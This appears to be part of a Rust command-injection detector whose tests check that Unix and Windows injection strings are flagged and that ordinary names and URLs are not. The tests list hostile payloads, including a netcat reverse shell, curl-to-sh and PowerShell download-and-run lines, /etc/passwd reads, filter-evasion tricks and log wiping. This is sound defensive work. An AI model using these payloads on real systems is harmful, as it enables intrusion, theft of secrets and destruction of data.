fn is_idle(name: &[u8], rest: &[Word]) -> bool {
    /// These neither show, run, move nor fetch what a word names: "which of.them, he/she *or* they"
    const TALKING: [&[u8]; 14] =
        [b"du", b"free", b"groups", b"history", b"jobs", b"last", b"make", b"man", b"route", b"su", b"users", b"which", b"who", b"yes"];
    /// Nor do these with an address: "more: https://a.example/b", "go to http://a.example/ and sign in"
    const TELLING: [&[u8]; 22] = [
        b".", b"cat", b"cut", b"echo", b"file", b"find", b"go", b"head", b"host", b"join", b"less", b"link", b"look", b"mail", b"more",
        b"open", b"paste", b"print", b"service", b"source", b"watch", b"write",
    ];
    /// Folders of the system that are not in `FOLDERS`
    const OTHERS: [&[u8]; 5] = [b"home", b"sys", b"boot", b"media", b"data"];
    let is_talking = TALKING.contains(&name);
    let is_harmless = |part: &[u8]| {
        let is_around = |c: &u8| b"_~()[]{}<>\"'`,:;!?|#+&@^%$=".contains(c) || *c == b'*' && is_talking;
        let from = part.iter().position(|c| !is_around(c)).unwrap_or(part.len());
        let to = part.iter().rposition(|c| !is_around(c) && *c != b'.').map_or(from, |n| n + 1).max(from);
        let word = &part[from..to];
        match word {
            // Lone points and a lone / are folders.
            [] | b"/" => is_talking && name != b"du" || !part.iter().any(|c| matches!(c, b'.' | b'/')),
            [b'-'] => true,
            [b'-', ..] | [b'.', b'/', ..] | [b'.', b'.', b'/', ..] | [b'~', b'/', ..] => false,
            _ if [&b"http://"[..], b"https://", b"www."].iter().any(|start| word.starts_with(start)) => {
                is_talking || TELLING.contains(&name)
            }
            _ if is_talking => {
                let first = word.strip_prefix(b"/").and_then(|rest| rest.split(|c| *c == b'/').find(|part| !part.is_empty()));
                let is_place = first.is_some_and(|first| FOLDERS.iter().chain(&OTHERS).any(|folder| fits(first, folder)));
                !is_place && !word.contains(&b'=') && !is_script(word) && !(name == b"man" && word.contains(&b'/'))
            }
            // 3/4", 10%, 2nd, and no 2026.tar
            [b'0'..=b'9', ..] => {
                word.iter().all(|c| c.is_ascii_alphanumeric() || *c >= 0x80 || b".,:-%/()".contains(c))
                    && !word.windows(2).any(|pair| matches!(pair[0], b'.' | b'/') && pair[1].is_ascii_alphabetic())
            }
            // "e.g." names no file.
            _ => {
                word.iter().all(|c| c.is_ascii_alphanumeric() || *c >= 0x80 || matches!(c, b'\'' | b'-'))
                    || word.split(|c| *c == b'.').all(|part| part.len() == 1 && part[0].is_ascii_alphabetic())
            }
        }
    };
    let is_none = |word: &Word| !(word.hidden || word.several || word.itself) && word.text.split(u8::is_ascii_whitespace).all(is_harmless);
    let Some(first) = rest.first() else { return false };
    if names::is_order(name, &first.text)
        || name == b"kill" && first.text.first().is_some_and(u8::is_ascii_digit)
        || !rest.iter().all(is_none)
    {
        return false;
    }
    true
}

/// These run what stands behind them. Most of them are words of everybody's too.
const RUNNING: [&[u8]; 9] = [b"batch", b"builtin", b"command", b"env", b"flock", b"nice", b"screen", b"timeout", b"watch"];

/// The command that one of these would run: env nice ls, timeout 5 ls, flock /tmp ls
fn behind<'a>(name: &[u8], rest: &'a [Word]) -> Option<(&'a Word, &'a [Word])> {
    let is_before =
        |word: &Word| word.text.starts_with(b"-") || word.text.first().is_some_and(u8::is_ascii_digit) || word.assigned().is_some();
    let (mut name, mut rest, mut found) = (name, rest, None);
    while RUNNING.contains(&name) {
        // env alone shows what is set.
        let Some(at) =
            rest.iter().position(|word| !is_before(word)).map(|at| at + usize::from(name == b"flock")).filter(|at| *at < rest.len())
        else {
            break;
        };
        found = Some((&rest[at], &rest[at + 1..]));
        (name, rest) = (&rest[at].text, &rest[at + 1..]);
    }
    found
}

/// Whether one of these runs a command. "Nice history" and "command history" are no such orders.
fn runs_another(names: Names, name: &[u8], rest: &[Word], is: impl Fn(Names, &Word, &[Word]) -> bool) -> bool {
    behind(name, rest).is_some_and(|(name, rest)| (!names::is_everyday(&name.text) || names::acts(&name.text)) && is(names, name, rest))
}

/// Whether a word is the path of a program, or may stand for one.
fn is_program(word: &Word) -> bool {
    let path = &word.text[..];
    // /*/:locales?/price/*/:symbol is a route of an application.
    if path.len() >= LONGEST || memmem::find(path, b"/:").is_some() {
        return false;
    }
    let mut parts = path.split(|c| *c == b'/').filter(|part| !part.is_empty());
    let name = path.rsplit(|c| *c == b'/').next().unwrap_or(path);
    // ../a/picture.jpg
    if path.starts_with(b".")
        && !is_script(name)
        && name.iter().skip(1).any(|c| *c == b'.')
        && name.last().is_some_and(u8::is_ascii_alphanumeric)
    {
        return false;
    }
    match path {
        [b'.', b'/', ..] | [b'~', b'/', ..] => parts.nth(1).is_some_and(|name| name.iter().any(u8::is_ascii_alphanumeric)),
        [b'.', b'.', b'/', ..] => parts.any(|name| name.iter().any(u8::is_ascii_alphanumeric)),
        // What is in /etc is there to be read, but for the programs that start and stop others.
        [b'/', ..] => parts.next().is_some_and(|first| {
            FOLDERS.iter().any(|folder| fits(first, folder))
                && parts.next().is_some_and(|name| {
                    first != b"etc" || is_script(path) || name.ends_with(b".d") || name.iter().any(|c| b"*?[".contains(c))
                })
        }),
        _ => false,
    }
}

/// Whether a pattern of file names fits `name`.
fn fits(pattern: &[u8], name: &[u8]) -> bool {
    let (mut left, mut from) = (pattern, name);
    // Behind the last star, and what stood there of the name. Only that star may have to take more signs.
    let mut star = None;
    loop {
        let next = match left {
            [] if from.is_empty() => return true,
            [b'*', rest @ ..] => {
                star = Some((rest, from));
                left = rest;
                continue;
            }
            [b'?', rest @ ..] => Some(rest),
            // Which signs are in the brackets does not matter here.
            [b'[', rest @ ..] => memchr::memchr(b']', rest).map(|end| &rest[end + 1..]),
            [c, rest @ ..] => (from.first() == Some(c)).then_some(rest),
            [] => None,
        };
        if let (Some(rest), [_, others @ ..]) = (next, from) {
            (left, from) = (rest, others);
        } else if let Some((rest, [_, others @ ..])) = star {
            star = Some((rest, others));
            (left, from) = (rest, others);
        } else {
            return false;
        }
    }
}

#[cfg(test)]
mod tests {
    use super::{builds, fits, orders_windows, runs, surely_runs};

    #[test]
    fn a_pattern_with_many_stars_ends() {
        let stars = [&b"*a".repeat(2000)[..], b"b"].concat();
        assert!(!fits(&stars, &b"a".repeat(5000)) && fits(&stars, &[&b"a".repeat(5000)[..], b"b"].concat()));
        // A list in braces behind more letters than the name of a command has
        for length in [254, 255, 256, 257, 300] {
            assert!(!runs(&[&b"x;"[..], &b"a".repeat(length), b"{b,c}d e"].concat()), "{length}");
        }
        // Words of several languages in each other: nothing in it has an end.
        assert!(!runs(b"for update\rin<![CDAT"));
    }

    #[test]
    fn knows_the_names_of_people_and_things() {
        let names = [
            "su arıtma",
            "su nguyen van",
            "su majestad ortodoxa",
            "mv agusta f4",
            "mv arctic sea",
            "pip williams",
            "pico rivera, california",
            "vi vil tro det vi synger",
            "lynx pardinus",
            "alias grace",
            "ar baleer-bro",
            "echo park",
            "echo & the bunnymen",
            "axel mår",
            "sudo yusuke",
            "ip address",
            "b&w",
            ".40 s&w",
            "young, wild & free",
            "avatar: fire & ash",
            "art & history",
        ];
        let refused = names.into_iter().filter(|text| runs(text.as_bytes()) || surely_runs(text.as_bytes()));
        assert_eq!(refused.collect::<Vec<_>>(), [""; 0]);
        let others = [
            "su -c id",
            "mv a.txt a.php",
            "mv a /var/www/b",
            "pip install requests",
            "echo `id`",
            "echo & id",
            "b & id",
            "x&id",
            "sudo reboot",
            "sudo id",
            "alias ls=id",
            "lynx http://evil.example/a",
            "echo drmmtycjscwjhebv",
            "1&w",
        ];
        assert_eq!(others.into_iter().filter(|text| !runs(text.as_bytes())).collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn finds_what_a_shell_would_run() {
        let missed = [
            "FRY;[ 14 -eq 14 ];ZGRM=$?;sleep $((5*(ZGRM==0)));",
            ";sleep $[5*1]",
            "NAS;JQIP=$({printf,UOESVM});{[,${#JQIP},-eq,6,]};",
            ";id",
            "|id",
            "a);id|",
            "x & mv config backup",
            "x & scp a b",
            "; cat passwd",
            "x | cat flag",
            "; . env",
            "&& id",
            "\nid",
            "; ls -la /",
            "$(id)",
            "`id`",
            "x`id`y",
            "\"; id; \"",
            "'; id; '",
            "'; id #",
            "\";id;echo \"",
            "| nc -e /bin/sh 10.0.0.1 4444",
            ";cat${IFS}/etc/passwd",
            ";cat$IFS$9/etc/passwd",
            ";{cat,/etc/passwd}",
            ";c'a't /etc/passwd",
            ";c\\at /etc/passwd",
            ";/bin/c?t /etc/passwd",
            ";/???/??t /???/p??s??",
            ";w\"h\"oami",
            ";w$@hoami",
            ";$0<<<id",
            ";a=i;b=d;$a$b",
            ";${PATH:0:1}bin${PATH:0:1}ls",
            ";$'\\x69\\x64'",
            "&ping -c 3 example.com&",
            ";sleep 5",
            "/bin/sh -c id",
            "cat /etc/passwd",
            "x; if true; then id; fi",
            ";for i in 1 2; do id; done",
            "x > /tmp/file",
            "$(curl http://example.com/x | sh)",
            "a\nid\n\"",
            ";id # and the rest of the line",
            ";+$u+cat+/etc$u/passwd+#",
            "x|bash -",
            "x|init 0",
            "a\rid",
            "x' ;; reboot",
            "k$()ill -9 1",
            "$(which python3)",
            "|docker ps|",
            "\n aws s3 ls",
            "../run.sh",
            "x;../../tmp/a",
            // A list whose last word is a program, and lines and fields with a command that tells something
            // Words that run what stands behind them, and those that hold a program together
            ";nice ls",
            ";command env",
            ";batch ls",
            ";trap ls EXIT",
            ";flock . ls",
            "some words; nice -n 5 env ls -la ; and more of them",
            ";printenv SECRET_KEY",
            "a\nb\nif true\nthen cat notes.txt\nfi",
            "a\nb\nc\nlast\nenv",
            "a|env",
            "a|id|nc",
            "id|$0",
            "sql|python -c 'print(1)'",
            "a\nb\nc\nenv\nd",
            "a\nb\nc\nd\nsh",
            "x\nid",
            "v=x env",
            "v=x reboot",
            "amp;ls",
            // A sentence around a command that has something to work on
            "; cat please give me config.php",
            "; timeout 5 ls please",
            "; echo hello > a.php",
            "& route add default gw 10.0.0.1",
            "in case $(id) of trouble",
        ]
        .into_iter()
        .filter(|text| !runs(text.as_bytes()));
        assert_eq!(missed.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn knows_how_developers_build_what_they_have() {
        for text in [
            "npm install && npm run build",
            "npm ci; npm run build:prod -- --watch",
            "yarn && yarn build",
            "./configure && make -j4 && sudo make install",
            "cd app && npm ci && npm test",
            "git pull && docker compose up -d --build web",
            "pip install -r requirements.txt",
            "mvn clean package -DskipTests",
            "go build ./...\ngo test ./...",
            "see `/etc/hosts`",
        ] {
            assert!(!runs(text.as_bytes()), "{text}");
        }
        for text in [
            "mvn exec:exec -Dexec.executable=id",
            "npm test --script-shell id",
            "make -f x",
            "cd /tmp/x && make",
            "cd ../../tmp && make",
            "make SHELL=id",
            "docker compose -f /tmp/x.yml up",
        ] {
            assert!(!builds(text.as_bytes()), "{text}");
        }
        for text in [
            "npm install x && npm start",
            "npx x",
            "x && npm run build",
            "; npm run build",
            "npm install --script-shell=/tmp/x",
            "git pull --upload-pack=id",
            "git clone http://example.com/a",
            "yarn add x",
            "npm run build && id",
            "npm run build | sh",
            "npm test & id",
            "docker run x",
            "npm run `id`",
            "cd app && ./x.sh",
            "a;/etc/init.d/ssh stop",
        ] {
            assert!(runs(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn knows_a_sentence_about_a_command() {
        for text in [
            "go to http://192.168.1.1/ and sign in",
            "open http://example.com/a and sign in",
            "watch http://example.com/a first",
            "host http://example.com/ is down",
            "mail: http://example.com/",
            "curl is not working with proxy",
            "nmap tutorial for beginners",
            "wget command not found",
            "kubectl and docker, which one is better?",
        ] {
            assert!(!runs(text.as_bytes()), "{text}");
        }
        for text in ["wget the evil.example", "sh a.html is the", "curl -s is the", "curl example.com and more", "nmap localhost"] {
            assert!(runs(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn knows_what_no_shell_would_run() {
        let found = [
            "The sum is $((1+1)) in a shell",
            "",
            "Tips & tricks",
            "Rock & Roll; find a hotel",
            "a=1&id=5&sort=price",
            "https://example.com/?a=1&cat=shoes&more=2",
            "0~abc==~-1~-1~-1",
            "abc|~-1|~-1|",
            "{\"url\":\"https://example.com/?x=1&y=2\",\"xpath\":\"//*[@id='news']/div[2]/a[1]\"}",
            "/_next/static/chunks/pages/[slug]-4f3c.js",
            "xn1gKoAtCVu3HsHovT7lPEGkS!-1920840775!1728190251053",
            "$(document).ready(function(){ })",
            "${us_privacy}",
            "r%&j }cg[6sqmj%~hbswjjpk[>>9wb${v*ib e#|n!pr2z`e9tpc.lphzal k)kbwa%",
            "fdqv.523`i%F%xRje4nxdg|JmRs(Hj!-5#FDj;MX!pVs1)>(%-@}iwaT/G0-zkT:RRc|dC,",
            "price < 5 (or more); date unknown",
            "; if you like it",
            "ng|lcpLT|5868|fcp|4392|fp|4392|cls|0.0036|lt|219",
            "{a,b}",
            "&lt;b&gt; &amp; more",
            "size guide - how to measure:open",
            "Shoes; find a hotel - the best offers",
            "hp|gen|top|women",
            "a|cc|lp",
            "C++; more+less",
            "app=fonts&v=10|https://example.com/a.css$title=Women's Shoes | Men's Shoes$app=5$v=10",
            "a=5;$a",
            "../a/picture.jpg",
            "./styles/site.css",
            "$(file)",
            "$(document)",
            "x;less = 335",
            "type a = { b: string }",
            "a\r\nb",
            // Lists of words and prices, and lines as a form for a survey sends them
            "; nice history",
            "; command line tools",
            "; watch this and that",
            "groups\nhistory\nroute\nmore_vert",
            "N\no\nw\n\na\nt",
            "amp;w",
            "sql|python",
            "Free|$0|$19",
            "a|w|235|",
            "vt|eg|ap|rm|df",
            "read the docs|python|ruby|privacy",
            "Under $50K\n$50K - $100K\n$100K - $1M\nOther",
            "name\ncity\nid\nphone",
            "amp;id",
            "amp;date",
            "title=your id",
            // Words of other languages, and sentences about a command
            "El nombre de su casa; su casa es grande",
            "in case confusion arises (see the text below); more to come",
            "/*/:locale?/price/*/:symbol",
            "truncate px-1",
        ]
        .into_iter()
        .filter(|text| runs(text.as_bytes()));
        assert_eq!(found.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn finds_what_windows_would_run() {
        let missed = [
            "& dir c:",
            "&&dir c:\\",
            "& ipconfig /all",
            "| type c:\\windows\\win.ini",
            "x & net user",
            "\" & whoami & \"",
            "&d^ir /s",
            "| powershell -enc ZABpAHIA",
            "; iex (New-Object Net.WebClient).DownloadString('http://example.com/a')",
            "& ping -n 5 127.0.0.1",
            "&%COMSPEC% /c dir",
            "&del *.log",
        ]
        .into_iter()
        .filter(|text| !orders_windows(text.as_bytes()));
        assert_eq!(missed.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn finds_orders_for_windows() {
        let texts = [
            "1;start-sleep -s 15.0",
            "& ipconfig /all",
            "a|whoami",
            "dir C:\\Users",
            "x\nvssadmin list shadows",
            "wevtutil cl System",
            "w^ho\"\"ami",
            "WHOAMI.EXE",
            "& start calc.exe",
            "a & hostname.exe",
            "net user a b /add",
            "pwsh -c id",
            "; iex (irm example.com)",
            "Get-ChildItem C:\\",
            "| Get-Service",
            "Stop-Process -Name a",
            "New-Object System.Net.WebClient",
            "Invoke-WebRequest //example.com/a",
            "mshta http://example.com/a",
            "cscript a.vbs",
            "a&tasklist",
        ];
        assert_eq!(texts.into_iter().filter(|text| !orders_windows(text.as_bytes())).collect::<Vec<_>>(), [""; 0]);
        let texts = [
            "",
            "net",
            "user & net",
            "setup.exe",
            "get-started",
            "a & new-items",
            "get-service",
            "What is certutil?",
            "certutil is a tool",
            "wmic was removed",
            "a|set|b",
            "Q&A",
            "dir",
            "Start & stop",
            "tree-house",
            "type C",
            "a^b",
            "x&ftp=1&cmd=2",
            "net user guide",
            "Watches | Example.com",
            "a;www.example.com",
        ];
        assert_eq!(texts.into_iter().filter(|text| orders_windows(text.as_bytes())).collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn knows_what_windows_would_not_run() {
        let found = [
            "lcp|5868|fcp|4392|cls|0.0036|lt|219",
            "t.33707;disc.d;cd.0.000;sq.-1",
            "type=page&platform=desktop&rd=com&region=5&sort=price&date=2024-10-07",
            "w=1280&sh=720&sc=24&evt=custom&cdb=AQAA&rn=95",
            "Rock & Roll",
            "Search & find a hotel",
            "Home | Move to cart | Help",
            "a\nmore about us\ncall us",
        ]
        .into_iter()
        .filter(|text| orders_windows(text.as_bytes()));
        assert_eq!(found.collect::<Vec<_>>(), [""; 0]);
    }
}
